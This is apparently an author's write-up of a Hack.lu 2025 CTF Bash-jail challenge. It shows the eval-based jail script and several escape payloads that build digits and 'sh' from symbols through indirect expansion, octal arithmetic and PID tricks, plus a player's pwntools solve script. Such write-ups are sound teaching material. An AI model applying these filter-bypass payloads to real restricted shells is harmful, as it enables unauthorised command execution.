---
title: SKAL - Hack.lu 2025
date: 2025-10-19
author: Alex Stephan
description: Bash Jail Challenge
tags:
  - CTF
  - hack.lu
toc: true
---

This is the first Challenge I ever created, I was inspired by a HackTheBox Challenge called [Broken Shell](https://app.hackthebox.com/challenges/Broken%2520Shell), which has a way more leanient RegEx.  
 I then thought to myself: *“How many characters are really needed to solve this Challenge?”* And out of that this Challenge was born!

# Overview

The Challenge consists of essentially one small Bash Script:
```bash
#!/usr/bin/env bash

RED="\e[31m"
GREEN="\e[32m"
BROWN="\e[33m"
RESET="\e[0m"
ALLOWED_CHARS='^[${}![:space:]:_=()]+$'

echo -e "\e[1;34m
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣀⠀⠀⣀⣄⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⡴⠦⣤⣴⡟⠉⠉⡗⠚⡇⠀⠈⡷⢤⠖⠒⠲⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⢀⣀⡇⠀⠀⢸⠀⡇⠀⠀⠇⠀⡇⠀⠀⡇⢸⠀⠀⢠⠋⡝⠉⠓⢦⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⢠⠊⠁⢣⢰⠀⠀⠈⡆⢳⠀⠀⠀⠀⡇⠀⢸⠀⡇⠀⠀⡜⢰⠃⠀⠀⡜⢦⢤⣀⠀⠀⠀⠀⠀
⠀⠀⠀⡠⢴⠻⡀⠀⠈⡎⡇⠀⠀⢃⢸⠀⠀⢸⠀⡇⠀⢸⢀⡇⠀⢠⠃⡎⠀⠀⡼⢡⠃⠀⠙⡆⠀⠀⠀⠀
⠀⠀⢸⠁⠀⢣⢱⡀⠀⢸⣸⡀⠀⢸⠈⡄⠀⢸⠀⡇⠀⠘⢸⠀⠀⡸⢰⠁⠀⢰⢡⠏⠀⠀⡜⡿⢤⡀⠀⠀
⠀⣠⠞⣷⡄⠀⢣⢣⠀⠀⢧⢇⠀⠈⡆⡇⠀⢸⠀⡇⠀⡇⡼⠀⢀⠇⡏⠀⢠⢇⠎⠀⢀⡜⡜⠁⠀⢳⠀⠀
⢸⡁⠀⠈⢻⣦⠀⢫⢧⠀⠘⡾⡄⠀⣇⢡⠀⢸⠀⡇⠀⡇⡇⠀⣸⢸⠀⢀⠏⡜⠀⢀⢎⠞⠀⢀⡴⡻⡄⠀
⣰⠻⣆⠀⠀⠻⣷⡀⢻⣇⠀⢹⢧⠀⢸⢸⠀⢸⠀⡇⢠⢿⠃⠀⡇⡇⠀⡜⡾⠀⢠⢾⠎⠀⡰⢫⠞⠀⡟⠀
⢹⣅⠙⢷⣄⠀⠙⣷⡀⢻⡄⠈⣿⡄⠘⡞⡆⢸⠀⡇⢸⢸⠀⢸⣸⠀⡸⡽⠁⢠⣯⠋⣠⣾⡖⢁⡠⠚⣿⡄
⠘⣏⠳⣄⠙⣦⡀⠘⢧⠀⢻⡄⠸⣧⠀⠇⡇⢸⠀⡇⢸⡌⠀⣇⠇⢰⣱⠁⣠⡻⢃⡴⡷⢋⡴⢋⡤⣺⠇⠀
⠀⢹⡕⢄⠑⢌⠛⢦⠈⢣⡀⢻⡀⢳⠀⢸⢳⢸⠀⡇⣎⡇⢸⠽⢠⠇⠁⣰⡿⢡⣾⢞⣴⣯⡔⣫⢴⠟⠀⠀
⠀⠀⠙⢦⣝⢦⡑⢄⠳⣌⠳⡈⢧⠈⡆⠸⣼⠸⡀⡇⡏⠁⡏⢀⠎⠀⡰⠉⡱⠋⡡⣫⣞⣽⣋⣴⠟⠀⠀⠀
⠀⠀⠀⠀⠉⠻⢿⣮⡳⣌⢦⡱⡌⣆⢸⠀⡟⡆⡇⡇⡇⢸⠁⡜⠀⡼⠁⡜⠁⣪⠞⣿⡵⠟⠉⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠙⡾⣾⣷⣵⡜⡜⡄⠇⢣⡇⡇⢳⠁⡎⠀⠀⡼⢁⠞⠠⢾⡵⠟⠉⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⣷⠈⠛⢿⣾⣾⣾⠘⠈⠁⠇⠀⠀⠁⠀⠾⠁⢀⣤⠞⢫⡗⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠘⢧⣄⠀⠙⠿⣟⠀⠀⠀⠀⠀⠀⠀⠀⢀⡴⠛⣡⡴⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠙⠒⠦⠬⠷⢄⡀⠀⠀⠀⣠⠴⠟⠚⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠛⠒⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"

echo -e "${BROWN}\n[*] Tillåtna tecken: $ALLOWED_CHARS\n${RESET}"

while true; do
    echo -e "${GREEN}$$@skal${BROWN}$ ${RESET}\c"
    read -rs command
    if [[ $command =~ $ALLOWED_CHARS ]]; then
        eval "$command"
    else
        echo -e "${RED}[-] Fel: Kommandot innehåller otillåtna tecken.${RESET}\n"
    fi
done
```
This script defines a list of allowed Chars, checks the user input against that list and then executes it via `eval`.

This means the following Characters are allowed:

```bash
$
{
}
!
[:space:] => space, form-feed, newline, carriage-return, tab, and vertical-tab
:
_
=
(
)
```


```mermaid
flowchart TD;
  subgraph identifier[" "]
    direction LR
    start1[ ] ---|intended| stop1[ ]
    style start1 height:0px;
    style stop1 height:0px;
    start2[ ] ---|unintended| stop2[ ]
    style start2 height:0px;
    style stop2 height:0px;
  end;
  
  start(( ));
  start --> s1(Substring Expansion);
  s1 --> s2(Octal Interpretation);
  s1 --> s3(PID Derivation)
  s1 --> s5(7*shift)
  s2 --> s6[Shell]
  s3 --> s6
  s5 --> s6

 

  linkStyle default stroke-width:2px,stroke:#FFFF99,fill:none;
  linkStyle 1,3,5,6,8 stroke-width:2px,stroke:#4B9CD3,fill:none;
  style identifier fill:#1d1d1d,color:#FFFFFFFF;
```

# Prerequisites

So the goal is to get a unrestricted Bash Shell by executing `bash`, `sh` or an equivalent of it.

But the Problem is that all characters are not whitelisted, therefore we have to derivate the Characters somehow.

Reading the [Bash Manual](https://www.gnu.org/software/bash/manual/bash.html) we can find some Variables we can access with our restricted Charset:

> [!INFO]
> `$_` Expands to the last argument to the previous simple command executed in the foreground
>
> `$$` Expands to the process ID of the shell.
>
> `$!` Expands to the process ID of the job most recently placed into the background

`$_` expands to `command` in our case, which is not especially helpful to execute `sh`, as these characters are not in the Variable.

The other two Variables also don't seem helpful at first glance.

Another interesting Variable in the Bash Manual is `$0`, as it expands to the name of the shell or shell script, which is set to `/app/skal.sh`, as we know by analyzing the Dockerfile.
> [!INFO]
> Expands to the name of the shell or shell script. This is set at shell initialization. If Bash is invoked with a file of commands, $0 is set to the name of that file.

But the problem is that 0 is not in our allowed charset, so we somehow need to derive the 0 to access the variable.

This seems easy at first glance, as we can just use `$(($$!=$$))`, which evaluates to 0.

Another important aspect is to realize that it is possible to assign variables with the name `n * underscore`.

```bash
__=$(($$!=$$))
```

# Indirect Expansion

```bash
3@skal$ __=$(($$!=$$))
3@skal$ $($__) 
/app/skal.sh: line 36: 0: command not found
```

We would expect the result to be the script being executed, but apparently something has gone wrong, the parameter variable `$0` wasn’t properly expanded.

So let’s circle back and check the Bash Manpage why this isn’t working:

<https://www.gnu.org/software/bash/manual/bash.html#Shell-Parameter-Expansion>


> [!INFO]
> If the first character of parameter is an exclamation point (!), and parameter is not a nameref, it introduces a level of indirection. Bash uses the value formed by expanding the rest of parameter as the new parameter; this is then expanded and that value is used in the rest of the expansion, rather than the expansion of the original parameter. This is known as indirect expansion.
> 
> The value is subject to tilde expansion, parameter expansion, command substitution, and arithmetic expansion. If parameter is a nameref, this expands to the name of the variable referenced by parameter instead of performing the complete indirect expansion.

In other words the 0 is not expanded and interpreted as the Variable `$0` but rather as the String `0`.

That’s the reason why the `!` was added to the RegEx in this Challenge. Using this Knowledge we just have to append the exclamation mark to the parameter:

```bash
__=$(($$!=$$))
${!__}
```

## Substring Expansion

Now what we want is to extract the `sh` from the variable and execute only that. Bash has a nice feature for slicing strings called [Substring Expansion](https://www.gnu.org/software/bash/manual/bash.html#Shell-Parameter-Expansion):

```bash
${parameter:offset:length}
${!__:10:2}
```

> [!INFO]
> Extracts a substring from `parameter` beginning at the char `offset` with a length of `length`


But unfortunately we do not have access to Numbers!

So we need to find a way to get all Numbers from 1-9 as variables and then use them for Substring Expansion.

We can only get the numbers 1 and 0 like this:

```bash
$_ $(($$==$$)) => 1
$_ $(($$!=$$)) => 0
$_ $(($$==$_)) => 0
```

# Octal Interpretation

So let’s check the Shell Arithmetic Section from the Bash Manpage:

<https://www.gnu.org/software/bash/manual/bash.html#Shell-Arithmetic>

All of the useful operators are not allowed by the RegEx, but at the end of the section we find the following:


> [!INFO]
> Integer constants follow the C language definition, without suffixes or character constants. Constants with a leading 0 are interpreted as octal numbers.

Great, this means we can generate arbitrary numbers like this:

```bash
echo $((011)) => 9
```

So let’s define two variables for 0 and 1 to get 9:

```bash
__=$(($$==$$))
___=$(($$!=$$))
$(($___$__$__)) => 9
```

Great, so this way we can generate arbitrary numbers and store them, for our Payload. As we cannot generate `10` directly, we can generate 9 and then we only need to slice away the 0:

```bash
__=$(($$==$$)) #1 
___=$(($$!=$$)) #0 
____=$(($___$__$__)) #9

_____=${!___:____} #.sh
${_____:__} # sh
```

# PID Derivation

> TLDR: Divide the PID to get the required Numbers or increase it

The PID increases every time we connect via netcat or start a sub-shell, so we can very fast get the first char to be 10!

```bash
__=$(())
${!__}
```

Now do that 7 times to get the PID to 10 and then use the PID for substring slicing:
```bash
__=$(())
___=$$
____=${!__}
${____:___}
```

Another way to get arbitrary numbers is to use the `/` for the division. We can extract it from the first char of `$0`:

```bash
___=$(($$!=$$))
___=${!___:$(($$!=$$)):$(($$==$$))}
```

Now we can create numbers consisting of 0 and 1 and divide them by the first/second character from the PID or the whole PID. As the PID is dynamic, the operations have to be calculated each time.

# 10 x Shift

This unintended Solution works by just shifting the `$0` by 1 in a loop so that only `sh`is left:

```bash
___=$(( __ == __ )) # 1
__=$(( ___ == ____ )) # 0

______=${!__}        -> index 0
______=${______:___} -> index 1
______=${______:___} -> index 2
______=${______:___} -> index 3
.....
```

# Command Variable

As noted before the `$_` Variable was set to `command`.

Someone found an unintended solution by just extraction the `d` from the variable to execute `d`:
```python
from pwn import *
r = remote('skal.solven.jetzt', 1024)
r.recvuntil(b'$ ')
r.sendline(b'__=${_:$$}')
r.recvuntil(b'$ ')
r.sendline(b'___=${__:$$}')
r.recvuntil(b'$ ')
r.sendline(b'____=$___$___')
r.recvuntil(b'$ ')
r.sendline(b'$($____)')
r.sendline(b'../readflag')
r.shutdown('send') # <--- close only the sending direction
print(r.recvuntil(b'Fel').decode())
```

Kudos for this smart idea!
